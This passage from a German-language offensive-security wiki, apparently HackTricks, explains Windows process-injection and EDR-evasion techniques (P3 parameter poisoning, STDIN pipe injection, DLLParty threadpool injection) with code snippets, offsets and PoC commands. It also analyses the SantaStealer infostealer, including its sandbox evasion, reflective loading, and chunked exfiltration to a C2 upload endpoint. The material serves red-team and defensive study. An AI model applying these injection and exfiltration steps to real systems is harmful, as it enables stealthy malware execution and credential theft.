## <span class="translation-source-anchor" id="process-parameter-poisoning-p3"></span>Vergiftung von Prozessparametern (P3)

Die Vergiftung von Prozessparametern (P3) ist eine **Technik zur Prozessinjektion und EDR-Umgehung** , die den klassischen Remote-Schreibpfad (`VirtualAllocEx` + `WriteProcessMemory`) vermeidet. Statt Bytes in einen bereits laufenden Zielprozess zu kopieren, nutzt sie aus, dass Windows **ausgewählte Startparameter von `CreateProcessW` in den Kindprozess kopiert** und sie in `PEB->ProcessParameters` (`RTL_USER_PROCESS_PARAMETERS`).<sup>[[28]](#references)[[29]](#references)</sup>

### <span class="translation-source-anchor" id="poisonable-carriers-copied-by-createprocessw"></span>Vergiftbare Datenüberträger, die von `CreateProcessW` kopiert werden

Nützliche Datenüberträger sind:

- `lpCommandLine` → `RTL_USER_PROCESS_PARAMETERS.CommandLine`
- `lpEnvironment` (mit `CREATE_UNICODE_ENVIRONMENT`) → `RTL_USER_PROCESS_PARAMETERS.Environment`
- `STARTUPINFO.lpReserved` → `RTL_USER_PROCESS_PARAMETERS.ShellInfo`

Praktische Einschränkungen für Datenüberträger:

- `lpCommandLine` muss für `CreateProcessW` auf **beschreibbaren Speicher** verweisen und ist auf **32.767 Unicode-Zeichen** einschließlich des Nullterminators begrenzt.
- `lpEnvironment` muss ein Unicode-Umgebungsblock aus aufeinanderfolgenden Zeichenfolgen im Format `NAME=VALUE\0` sein, gefolgt von einem zusätzlichen `\0`.
- `lpReserved` ist offiziell reserviert. Daher sollte die Zuordnung zu `ShellInfo` als Implementierungsdetail und nicht als stabiler, dokumentierter Vertrag behandelt werden.

Dadurch wird die normale Prozesserstellung zum **Primitiv für die Übertragung von Nutzdaten**. Der Operator erstellt den untergeordneten Prozess mit vom Angreifer kontrollierten Startdaten und überlässt Windows das Kopieren zwischen den Prozessen.

### <span class="translation-source-anchor" id="remote-lookup-flow-without-remote-write-apis"></span>Ablauf der Remote-Auflösung ohne Remote-Schreib-APIs

Nach dem Erstellen des untergeordneten Prozesses lässt sich der kopierte Puffer mit **Nur-Lese** -Primitiven auflösen:

1. `NtQueryInformationProcess(ProcessBasicInformation)` → `PROCESS_BASIC_INFORMATION.PebBaseAddress` abrufen
2. Den Remote-`PEB` lesen
3. `PEB.ProcessParameters` folgen
4. `RTL_USER_PROCESS_PARAMETERS` lesen
5. Den ausgewählten Zeiger verwenden:
   - `parameters.CommandLine.Buffer`
   - `parameters.Environment`
   - `parameters.ShellInfo.Buffer`

Minimaler Ablauf:

```c
NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), &retLen);
NtReadVirtualMemoryEx(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), &bytesRead, 0);
NtReadVirtualMemoryEx(hProcess, peb.ProcessParameters, &params, sizeof(params), &bytesRead, 0);
// params.CommandLine.Buffer / params.Environment / params.ShellInfo.Buffer
```

### <span class="translation-source-anchor" id="executing-the-copied-parameter-buffer"></span>Den kopierten Parameterpuffer ausführen

Der kopierte Parameterbereich ist normalerweise `RW`, nicht ausführbar. Eine gängige P3-Kette ist:

1. Den Prozess normal erstellen (nicht angehalten)
2. Die gewählte Parameterseite mit `NtProtectVirtualMemory` / `VirtualProtectEx` ausführbar machen
3. Den bereits in `PROCESS_INFORMATION` zurückgegebenen Handle des Hauptthreads wiederverwenden
4. Die Ausführung mit `NtSetContextThread` umleiten (`CONTEXT_CONTROL`, `RIP` überschreiben)

Anders als bei klassischen Thread-Hijacking-Abläufen sind hierfür **keine** Aufrufe von `SuspendThread` / `ResumeThread` erforderlich; der Kontext kann direkt über den zurückgegebenen Handle des Hauptthreads geändert werden.

Dadurch werden mehrere APIs vermieden, die häufig auf Injection überwacht werden:

- `VirtualAllocEx` / `NtAllocateVirtualMemory(Ex)`
- `WriteProcessMemory` / `NtWriteVirtualMemory`
- `CreateRemoteThread` / `NtCreateThreadEx`
- oft auch `SuspendThread` / `ResumeThread`

### <span class="translation-source-anchor" id="null-byte-limitation-and-staged-shellcode"></span>Beschränkung durch Nullbytes und gestaffelter Shellcode

Alle drei Träger sind **Zeichenfolgen oder zeichenfolgenähnliche Daten**. Daher wird eine rohe Nutzlast mit `0x00` während der Übertragung abgeschnitten. Eine praktische Lösung ist eine **erste Stufe ohne Nullbytes** , die Konstanten zur Laufzeit rekonstruiert und anschließend eine beliebige zweite Stufe lädt.

Ein einfaches Muster ist die XOR-basierte Synthese von Konstanten:

```asm
mov rax, XOR_A
mov r15, XOR_B
xor rax, r15 ; result = desired value, without embedding 0x00 bytes
```

So kann die erste Stufe Zeichenfolgen auf dem Stack, API-Argumente, DLL-Pfade oder einen Shellcode-Loader für die zweite Stufe erstellen, ohne Nullbytes in den übertragenen Parameter einzubetten.

### <span class="translation-source-anchor" id="stack-based-api-calls-from-the-first-stage"></span>API-Aufrufe auf dem Stack aus der ersten Stufe

Wenn die erste Stufe APIs wie `LoadLibraryA` aufrufen muss, kann sie:

- die Zeichenfolge bzw. den Puffer auf dem Stack des Zielprozesses ablegen
- den **32 Byte großen x64-Schattenbereich** reservieren
- `RCX`, `RDX`, `R8` und `R9` auf Konstanten oder relative Zeiger bezogen auf `RSP` setzen
- `RSP` vor dem Aufruf **an einer 16-Byte-Grenze ausrichten**

Anschließend kann eine zweite Stufe vom Stack in eine `PAGE_READWRITE`-Speicherzuweisung kopiert, mit `VirtualProtect` in `PAGE_EXECUTE_READ` geändert und angesprungen werden. So lässt sich eine direkte RWX-Zuweisung vermeiden.

### <span class="translation-source-anchor" id="detection-ideas"></span>Erkennungsmöglichkeiten

Die Autoren nennen folgende vielversprechende Ansatzpunkte:

- `VirtualProtectEx` / `NtProtectVirtualMemory` machen **Prozessparameterseiten ausführbar**
- auf diese Schutzänderung folgt `SetThreadContext` / `NtSetContextThread`
- Remote-Lesezugriffe auf `PEB` und anschließend auf `RTL_USER_PROCESS_PARAMETERS`
- ungewöhnlich lange oder hochentropische Werte für `lpCommandLine`, `lpEnvironment` oder `STARTUPINFO.lpReserved` bei der Prozesserstellung

### <span class="translation-source-anchor" id="notes"></span>Hinweise

- P3 ist ein **Trick zur prozessübergreifenden Übertragung**, aber für sich genommen keine vollständige Ausführungsmethode: Für den kopierten Parameter sind weiterhin eine Änderung der Ausführungsberechtigung und eine Methode zur Umleitung der Ausführung erforderlich.
- `RtlCreateProcessReflection` / Dirty Vanity wurde von den Autoren in Betracht gezogen, aber verworfen, da intern verdächtige Primitiven wie `NtWriteVirtualMemory` und `NtCreateThreadEx` zum Einsatz kommen.

Informationen zur Payload-Übertragung über Threadbeschreibungen in einen **bereits vorhandenen** Windows-Prozess mit anschließender Übernahme der Rücksprungadresse eines wartenden Threads finden Sie unter [Thread Name-Calling and Waiting Thread Hijacking](windows-process-injection-thread-name-calling-waiting-thread-hijacking.md).

## <span class="translation-source-anchor" id="console-stdin-pipe-injection"></span>Injektion über eine Konsolen-STDIN-Pipe

Ein interaktiver Konsolenprozess kann ebenfalls als **Primitive zur Payload-Übertragung** dienen. Der Injektor leitet die Standardeingabe des Kindprozesses auf eine Pipe um und sendet eine Markierung gefolgt von Shellcode. Nachdem das Konsolenprogramm die Daten in seinen eigenen privaten Speicher eingelesen hat, sucht der Injektor diesen Puffer, macht ihn ausführbar und leitet einen Thread des Kindprozesses dorthin um. Dadurch werden `VirtualAllocEx` und `WriteProcessMemory` vermieden, es handelt sich jedoch weiterhin um eine Prozessinjektion und nicht um eine allgemeine Umgehung von EDR.<sup>[[41]](#references)</sup>

Trotz der Beschreibung als „Named Pipe“ ruft die Referenzimplementierung `CreatePipe` auf, wodurch eine **anonyme Pipe** erstellt wird. Windows implementiert anonyme Pipes intern mithilfe von eindeutig benannten Pipe-Objekten, aber der PoC wählt weder einen `\\.\pipe\<name>`-Pfad aus noch ruft er `CreateNamedPipe` auf. Die Implementierung erstellt vererbbare Handles mit einem standardmäßigen Sicherheitsdeskriptor, weist das Lese-Handle `STARTUPINFO.hStdInput` zu, setzt `STARTF_USESTDHANDLES` und startet einen neuen Kindprozess mit aktivierter Handle-Vererbung. Daher startet dieser PoC die bereitgestellte Konsolenanwendung; er bindet ihre Pipe nicht an einen bestehenden Prozess an.<sup>[[41]](#references)[[42]](#references)[[43]](#references)</sup>

### <span class="translation-source-anchor" id="reference-workflow"></span>Referenzablauf

Die Implementierung verwendet die folgende Abfolge:<sup>[[41]](#references)</sup>

1. Erstellen Sie anonyme Pipe-Paare für `STDIN` und `STDOUT` des Kindprozesses. Entfernen Sie die Vererbbarkeit der beiden Handles auf Elternseite und schließen Sie nach der Prozesserstellung im Elternprozess die Duplikate der Handles auf Kindseite.
2. Starten Sie eine interaktive ausführbare Datei wie `netsh.exe` oder `nslookup.exe` mit `CREATE_NEW_CONSOLE`. Der Kindprozess erbt die umgeleiteten Standard-Handles.
3. Senden Sie das vollständige binäre `rawData`-Array mit `WriteFile` über das `STDIN`-Handle auf Elternseite. Das Konsolenprogramm verarbeitet die Bytes und hinterlässt eine Kopie in einer seiner privaten, belegten Speicherregionen.
4. Durchlaufen Sie mit `VirtualQueryEx` den Adressraum des Kindprozesses, lesen Sie mögliche `MEM_PRIVATE`-Regionen mit `ReadProcessMemory` aus und suchen Sie nach dem Marker am Anfang von `rawData`.
5. Ändern Sie den Schutz des gefundenen Puffers mit `VirtualProtectEx` in `PAGE_EXECUTE_READWRITE`.
6. Ermitteln Sie den Hauptthread, halten Sie ihn an, setzen Sie `RIP` mit `NtSetContextThread` auf `found_address + 0x19` und setzen Sie ihn fort.

```powershell
InjectSetConsole.exe C:\Windows\System32\netsh.exe
```

Die bereitgestellte Implementierung ist spezifisch für x64: Sie ändert `CONTEXT.Rip`, und ihre eingebettete Nutzlast ist x64-Shellcode. `rawData` beginnt mit einem 25 Byte langen Marker; ausführbare Bytes beginnen daher am hexadezimalen Offset `0x19`. Wenn Sie die Nutzlast ersetzen, müssen Sie dieses Layout beibehalten oder Marker, Suchvektor, Array-Größe und Ausführungs-Offset gemeinsam aktualisieren. In den Quellcodekommentaren werden außerdem `0x0A`, `0x0D` und `0x1A` als problematische Zeichen aufgeführt. Dieser Ablauf ändert weder das Token noch die Berechtigungen des Kindprozesses.<sup>[[41]](#references)</sup>

Kleine native Hilfsprogramme und Muster für die Kompilierung von Nutzlasten finden Sie unter [Windows-C-Nutzlasten](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>Threadpool-Callback-DLL-Injektion ohne Shellcode (DLLParty)

DLLParty passt die Threadpool-Injektion im Stil von PoolParty so an, dass ein vorhandener Worker des Zielprozesses `LoadLibraryA` aufruft, anstatt einen injizierten Callback-Stub auszuführen. Der Dispatch-Mechanismus ist ein `TP_DIRECT`-Abschluss, der in den E/A-Abschlussport des Ziel-Threadpools eingereiht wird. Damit werden Prozessberechtigungen nicht umgangen: Der PoC ruft `OpenProcess(PROCESS_ALL_ACCESS)` auf und benötigt Lese-/Schreibzugriff auf den Zielspeicher sowie duplizierbare Handles für die Worker-Factory und den Abschlussport.<sup>[[46]](#references)[[47]](#references)</sup>

Unter Windows x64 übergibt der Worker einen Zeiger auf seine stackbasierte `TP_CALLBACK_INSTANCE` in `RCX`, dem ersten Callback-Argument. `LoadLibraryA` interpretiert denselben Zeiger als `LPCSTR`. Im getesteten Pfad erstellt `TppWorkerThread` den Zeiger bei `RSP+0x178`, während der erste reguläre Schreibzugriff auf dieses Objekt bei `RSP+0x1d0` erfolgt. Ein nullterminierter DLL-Pfad, der in dieses 0x58 Byte lange Präfix passt, kann daher am Anfang der Instanz stehen, ohne vor dem Dispatch überschrieben zu werden. Dies ist eine beobachtete Eigenschaft eines bestimmten Builds und keine dokumentierte Garantie der Windows-ABI.<sup>[[46]](#references)[[47]](#references)</sup>

Der Referenzablauf ist wie folgt:<sup>[[46]](#references)[[47]](#references)</sup>

1. Ermitteln Sie mit `NtQuerySystemInformation(SystemHandleInformation)` die Handles des Zielprozesses und identifizieren Sie `TpWorkerFactory`, indem Sie die Objekttypen abfragen. Duplizieren Sie ein Worker-Factory-Handle und fragen Sie `WorkerFactoryBasicInformation` ab; `StartParameter` liefert den remote gespeicherten `TP_POOL`. Überspringen Sie Factorys mit `TotalWorkerCount == 0`.
2. Lesen Sie `TP_POOL.CompletionPort` und durchlaufen Sie die private Worker-Liste des Pools. Im getesteten Windows-10-Build 19045 x64 (`ntdll.dll 10.0.19041.4842`) befindet sich ihr Kopf bei `pool+0x60`; jeder Link liegt bei `worker+0x10`, sodass der Callback-Instanz-Slot bei `worker+0x38` gleich `link+0x28` ist. Der PoC prüft Zeigerausrichtung, Link-Gegenseitigkeit, Pool-Zugehörigkeit, Thread-IDs ungleich null, doppelte Knoten und einen stabilen Listenanfang.
3. Schreiben Sie den DLL-Pfad in **jeden** gefundenen Worker-Slot, da die eingereihte Completion von jedem Worker verarbeitet werden kann. Platzieren Sie ein `TP_DIRECT` mit `Callback = LoadLibraryA` in beschreibbarem Speicher des Zielprozesses. Der PoC verwendet `last_slot-0x500` auf einem Worker-Stack statt `VirtualAllocEx`; dieser Offset ist experimentell und darf nicht mit aktiven Stack-Daten kollidieren.
4. Duplizieren Sie das Handle des Completion-Ports des Zielprozesses und rufen Sie `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)` auf. Die Adresse des entfernten `TP_DIRECT` ist der Completion-Schlüssel. Ein vorhandener Worker ruft dann `LoadLibraryA` mit seinem überschriebenen Callback-Instanzzeiger auf und lädt eine DLL, auf die der Zielprozess bereits zugreifen kann.

Der PoC akzeptiert eine Ziel-PID (`DLLParty.exe <target_pid>`) und verwendet einen fest codierten DLL-Pfad in `DLLParty.cpp`; legen Sie vor dem Erstellen einer x64-Executable einen für den Zielprozess zugänglichen Pfad fest. Außerdem verwendet er die `LoadLibraryA`-Adresse des eigenen Prozesses als entfernten Callback und setzt daher voraus, dass diese Adresse im Zielprozess gültig ist. Der Code prüft weder, ob die Pfadlänge das Präfix von 0x58 Byte überschreitet, noch, ob beim Durchlaufen der Worker ein Slot gefunden wurde, bevor das letzte Element indiziert wird. Überprüfen Sie die privaten Offsets, das Stack-Layout und den beschreibbaren Speicherbereich für den Ziel-Build erneut. Der Verzicht auf `CreateRemoteThreadEx`, Shellcode und `VirtualAllocEx` beseitigt weder prozessübergreifende Schreibvorgänge noch Telemetrie zum Laden von DLLs.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>SantaStealer: Vorgehensweisen zur dateilosen Umgehung von Abwehrmaßnahmen und zum Diebstahl von Zugangsdaten

SantaStealer (auch bekannt als BluelineStealer) zeigt, wie moderne Infostealer AV-Umgehung, Anti-Analyse und den Zugriff auf Zugangsdaten in einem einzigen Ablauf kombinieren.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Tastaturlayout-Prüfung und Sandbox-Verzögerung

- Ein Konfigurationsflag (`anti_cis`) listet installierte Tastaturlayouts mit `GetKeyboardLayoutList` auf. Wird ein kyrillisches Layout gefunden, legt das Sample eine leere `CIS`-Markierung an und beendet sich, bevor es die Stealer ausführt. So wird sichergestellt, dass es in ausgeschlossenen Sprachräumen nicht ausgelöst wird, während zugleich ein Artefakt für die Suche zurückbleibt.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Mehrschichtige `check_antivm`-Logik

- Variante A durchläuft die Prozessliste, hasht jeden Namen mit einer benutzerdefinierten rollierenden Prüfsumme und vergleicht sie mit eingebetteten Sperrlisten für Debugger und Sandboxes. Anschließend berechnet sie die Prüfsumme erneut für den Computernamen und prüft Arbeitsverzeichnisse wie `C:\analysis`.
- Variante B untersucht Systemeigenschaften (Mindestanzahl von Prozessen, kurze bisherige Laufzeit), ruft `OpenServiceA("VBoxGuest")` auf, um VirtualBox-Erweiterungen zu erkennen, und führt Zeitmessungen während Wartezeiten durch, um Einzelschritt-Debugging aufzuspüren. Jeder Treffer bricht den Ablauf ab, bevor Module gestartet werden.

### <span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Dateiloser Helfer und doppelte ChaCha20-Reflexivladung

- Die primäre DLL/EXE enthält einen Chromium-Zugangsdatenhelfer, der entweder auf die Festplatte geschrieben oder manuell in den Speicher abgebildet wird. Im dateilosen Modus löst er Importe und Relokationen selbst auf, sodass keine Helfer-Artefakte geschrieben werden.
- Dieser Helfer speichert eine DLL der zweiten Stufe, die zweimal mit ChaCha20 verschlüsselt ist (zwei 32-Byte-Schlüssel plus 12-Byte-Nonces). Nach beiden Durchläufen lädt er das Blob reflexiv (ohne `LoadLibrary`) und ruft Exporte auf: `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup`, abgeleitet von [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Die ChromElevator-Routinen verwenden prozessdirekte Systemaufrufe für reflexives Process Hollowing, um Code in einen laufenden Chromium-Browser einzuschleusen, übernehmen AppBound-Encryption-Schlüssel und entschlüsseln Passwörter, Cookies und Kreditkartendaten direkt aus SQLite-Datenbanken – trotz der ABE-Härtung.


### <span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Modulare In-Memory-Sammlung und Exfiltration über HTTP in Datenblöcken

- `create_memory_based_log` durchläuft eine globale Funktionszeigertabelle `memory_generators` und startet für jedes aktivierte Modul (Telegram, Discord, Steam, Screenshots, Dokumente, Browser-Erweiterungen usw.) einen Thread. Jeder Thread schreibt Ergebnisse in gemeinsam genutzte Puffer und meldet nach einer Join-Wartezeit von etwa 45 Sekunden die Anzahl der Dateien.
- Anschließend wird alles mit der statisch eingebundenen Bibliothek `miniz` als `%TEMP%\\Log.zip` gezippt. `ThreadPayload1` wartet dann 15 Sekunden und überträgt das Archiv in 10-MB-Blöcken per HTTP POST an `http://<C2>:6767/upload`, wobei eine Browser-`multipart/form-data`-Boundary (`----WebKitFormBoundary***`) vorgetäuscht wird. Jeder Block enthält `User-Agent: upload`, `auth: <build_id>`, optional `w: <campaign_tag>`; der letzte Block fügt `complete: true` hinzu, damit der C2 weiß, dass die Zusammensetzung abgeschlossen ist.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Fortgeschrittene Umgehungstechniken: Präzises Module Stomping](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – Blog](https://rastamouse.me/crystal-kit/)
- [4] [rasta-mouse/Crystal-Kit](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Aufrufstapel: Malware kommt nicht mehr ungestraft davon](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – Dokumentation](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – Beispiel](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – Beispiel](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – Spoofing von Aufrufstapeln per PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Neue Infektionskette und ConfuserEx-basierte Verschleierung bei DarkCloud Stealer](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Sollte man seinem Zero Trust vertrauen? Umgehung der Zscaler-Posture-Prüfungen](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Vor ToolShell: Einblicke in frühere Ransomware-Aktivitäten von Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: Missbrauch weitergeleiteter Exporte](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Inventar weitergeleiteter Exporte in Windows 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Suchreihenfolge für DLLs](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Prozesssicherheit und Zugriffsrechte](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – EKU-Referenz (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Prozessmonitor](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [CreateProcessAsPPL-Launcher](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – EDRs bekämpfen mit Unterstützung von Protected Process Light (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Die Schutzbarriere von Windows Defender mit der Ordnerumleitungstechnik durchbrechen](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – Referenz zum Befehl mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Hinter dem reinen Vorhang: Vom RAT über den Builder zum Programmierer](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer kommt in die Stadt: ein neuer, ambitionierter Infostealer](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – Entschlüsselung der Chrome-App-Bound-Verschlüsselung](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: Node.js-Malware mit API-Tracing abwehren](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Dornröschen: Adaptix mit Crystal Palace schlafen legen](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – Vergiftung von Prozessparametern](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange Cyberabwehr – p3-Ladeprogramm](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Dornröschen II: CFG, CET und Stack-Spoofing](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Ekko-Schlafverschleierung](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com – ETW unter Dotnet verbergen](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com – Missbrauch von Chrome Remote Desktop bei Red-Team-Operationen: ein Praxisleitfaden](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research – BTR Reforged: Den Remediation-Treiber von Defender als Kernel-Operationsprimitive einsetzen](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Dump-GUY – BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Begleitcode zu MDSecs Function Peekaboo](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec – Function Peekaboo: Selbstmaskierende Funktionen mit LLVM entwickeln](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoft Learn – VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT – Quellcode von InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn – CreatePipe-Funktion](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn – Erstellen eines untergeordneten Prozesses mit umgeleiteter Ein- und Ausgabe](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian – GhostPack Necromancy: C#-Tools mit WasmForge neu schmieden](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge – C#-/.NET-Projekte kompilieren](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [Proof of Concept und Quellcode von DLLParty](https://github.com/epersic/DLLParty)
- [47] [DLLParty — Missbrauch der Threadpool-Interna für DLL-Injection ohne Shellcode](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [EMBER2024-Benchmark-Datensatz und thrember-Tooling](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [EMBER2024 zur Bewertung von Red-Team-Implants verwenden](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [MSec Operations – Erkennung durch maschinelles Lernen umgehen](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – XAML-basiertes .NET-Ladeframework NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – AMSI_RESULT-Aufzählung](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – IAntimalware::Scan-Methode](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz – Technische Analyse von 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [Überblick über tprtdll-Injection und Exportinventar](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [PoC für Trusted-Twin-Selbstinjektion](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [PoC für Trusted-Twin-Injektion in einen anderen Prozess](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)
- [58] [Forschungsarbeit zu ScriptBlock-Smuggling](https://www.mdpi.com/2624-800X/4/2/8)
- [59] [BC-SECURITY-PoC für ScriptBlock-Smuggling in PowerShell](https://github.com/BC-SECURITY/ScriptBlock-Smuggling/blob/main/ScriptBlockSmuggling.ps1)
- [60] [iPurple-Bericht zu ScriptBlock-Smuggling](https://ipurple.team/2026/11/11/scriptblock-smuggling/)

{{#include ../banners/hacktricks-training.md}}
